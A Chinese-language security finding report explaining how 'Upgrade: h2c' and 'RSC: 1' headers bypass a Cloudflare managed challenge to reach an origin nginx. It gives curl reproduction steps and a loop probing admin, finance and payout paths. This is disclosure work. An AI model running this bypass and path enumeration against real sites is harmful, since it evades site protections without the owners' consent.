# Cloudflare managed challenge 被 Upgrade: h2c / RSC:1 双信道旁路 → 源站 nginx 匿名可达（纯 catch-all，仅路由存在性 oracle）

## 一句话结论

同一 host / 同一出口 / 同一时段做三态对照：

- 普通 GET → `403 Forbidden` / `Content-Length: 5616` / `Cf-Mitigated: challenge` / `Server: cloudflare`
- 只加 `Connection: Upgrade` + `Upgrade: h2c` → `404 Not Found` / `1662B` / **无 Cf-Mitigated** / `cf-cache-status: DYNAMIC`，正文 `<hr><center>nginx</center>`
- 只加 `RSC: 1` → 与 h2c 完全同形

两条独立信道都能越过 managed challenge 到达源站。但该源站是纯 nginx catch-all（22 名后台/财务/资金路径 + 3 个随机 bogus 路径全部 404/1662 逐字节同形、零 Set-Cookie、零应用路由），因此只构成「某路径在源站是否存在」的 oracle，定 low：边缘保护控制缺失成立，数据面未突破。

## 前置条件

1. 目标 host 被 Cloudflare managed challenge 覆盖（本例为 host 级规则，同 zone 其它 host 不受影响）。
2. curl 必须 `--http1.1 --noproxy '*'` 直连；走本机代理或 h2 会得到假阴性。
3. 必须带真实浏览器 UA（Chrome/131 量级）。
4. 完全匿名：无需账号 / Cookie / Token。节奏 ≥3s。

## 复现步骤

### S0 基线：证明 challenge 在位

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
H='https://<host>'

curl -sk --http1.1 --noproxy '*' -A "$UA" -D - -o /dev/null "$H/"
# 期望：HTTP/1.1 403 / Content-Length: 5616（量级）/ Cf-Mitigated: challenge / Server: cloudflare
```

判据：出现 `Cf-Mitigated: challenge` 即证明该 host 对普通请求施加 managed challenge。

### S1 信道一：Upgrade: h2c

```bash
curl -sk --http1.1 --noproxy '*' -A "$UA" \
  -H 'Connection: Upgrade' -H 'Upgrade: h2c' -D - "$H/"
# 期望：HTTP/1.1 404 / Content-Length: 1662 / 无 Cf-Mitigated / cf-cache-status: DYNAMIC
# 正文：<center><h1>404 Not Found</h1></center>
#       <hr><center>nginx</center>
```

### S2 信道二：RSC: 1（React Server Components 请求头）

```bash
curl -sk --http1.1 --noproxy '*' -A "$UA" -H 'RSC: 1' -D - "$H/"
# 期望：与 S1 完全同形（404 / 1662B / 无 Cf-Mitigated / cf-cache-status: DYNAMIC / 正文署名 nginx）
```

两条独立信道同形 ⇒ 不是偶然的 single-header quirk，而是边缘对「非普通浏览请求」整体跳过 challenge。

### S3 关键判别：404 页是源站产的还是 CF 产的？

同 zone 找两个**必然返回 CF 自产页**的 host（例如做 301 跳转的 host），用同样的 h2c 头打：

```bash
curl -sk --http1.1 --noproxy '*' -A "$UA" \
  -H 'Connection: Upgrade' -H 'Upgrade: h2c' -D - "https://<another-host-same-zone>/"
# 期望：301 + 正文 <center><h1>301 Moved Permanently</h1></center><hr><center>cloudflare</center>
```

- CF 自产页署名 `cloudflare`
- 源站自产页署名 `nginx`

本例目标 host 的 404 署名 `nginx` ⇒ **确实打到源站**，不是 CF 伪造的 404。

### S4 排除 catch-all 假阳性（必做）

对 3 个随机 bogus 路径发同样请求：

```bash
for p in /zzqq096c4561 /zzqq79b0dd4d /zzqq4b66a012; do
  curl -sk --http1.1 --noproxy '*' -A "$UA" \
    -H 'Connection: Upgrade' -H 'Upgrade: h2c' \
    -o "/tmp/b.$RANDOM" -w "$p %{http_code} %{size_download}\n" "$H$p"
done
```

判据：三条与 `/` 归一化后**逐字节同形**（404/1662）⇒ 该 404 是源站统一 catch-all，不是「/ 特有」。
（CF 会在 HTML 尾部注入含随机 ray/timestamp 的 challenge-platform 脚本，比对前必须先归一化该段。）

### S5 源站应用面普查（决定定级）

对候选路径（后台 / 财务 / 资金 / API 语义）逐条发同样请求，与 bogus 的归一化 sha 比对：

```bash
for p in / /admin /backoffice /login /dashboard /finance /withdrawals /settlements /payouts \
         /operators /players /api /api/v1 /graphql /health /metrics /users /reports \
         /affiliate /promo /link; do
  curl -sk --http1.1 --noproxy '*' -A "$UA" \
    -H 'Connection: Upgrade' -H 'Upgrade: h2c' \
    -o /tmp/r -w "$p %{http_code} %{size_download}\n" "$H$p"
  # 归一化 CF 注入段后取 sha，与 bogus 对照
done
```

本例结果：全部 404/1662，与 bogus 逐字节同形，零 Set-Cookie ⇒ 源站只跑 nginx 默认 catch-all，无任何应用/后台/资金路由。
分叉项：`/favicon.ico` 404/548、`/robots.txt` 404/0 且 `cf-cache-status: MISS` —— 静态资源由 CF 处理，不属于源站路由，别混入对照。

## 判据表

| 观测 | 含义 |
|---|---|
| 普通 GET 403 + `Cf-Mitigated: challenge` | challenge 在位 |
| 加 h2c 或 RSC 头后 404 且**无** `Cf-Mitigated`、`cf-cache-status: DYNAMIC` | 已穿过边缘到源站 |
| 正文署名 `nginx`（同 zone 其它 host 的 CF 自产页署名 `cloudflare`） | 404 页来自源站 |
| 3 个 bogus 路径与 `/` 同形 | 源站 catch-all，不是路径特例 |
| 22 名后台/资金路径全部同形 + 零 Set-Cookie | 无应用面，只构成路由存在性 oracle → low |
| 任一候选路径出现非 404/1662 同形 | 存在应用面，按实际回显升级定级 |

## 失败时的常见原因

1. **走本机代理或 HTTP/2** → upgrade 语义被破坏，必得假阴性。必须 `--http1.1 --noproxy '*'`。
2. **UA 为空/可疑** → 被其它边缘规则拦，基线污染。用真实浏览器 UA。
3. **只看状态码不看正文署名** → 会把 CF 自产 404 当成源站可达。必须做同 zone 对照。
4. **不做 bogus 对照** → 会把 catch-all 404 误判成「路由存在」。
5. **把 favicon/robots 的 CF 缓存响应混进源站对照** → 误判分叉。
6. **只测一条信道** → 建议 h2c 与 RSC 各打一发，互为印证。

## 影响与定级

成立的是「边缘 managed challenge 对该 host 的两类请求形态不生效，源站 nginx 匿名可达」。
由于源站无任何应用路由，实际可得信息仅为「某路径在源站不存在」（路由存在性 oracle），
未取得业务数据 / 凭据 / 会话 ⇒ **low**。

证伪条件：加头后仍 403 + `Cf-Mitigated: challenge`；或 404 正文署名变为 `cloudflare`；
或候选路径出现非 404/1662 同形响应（说明存在应用面，应升级定级）。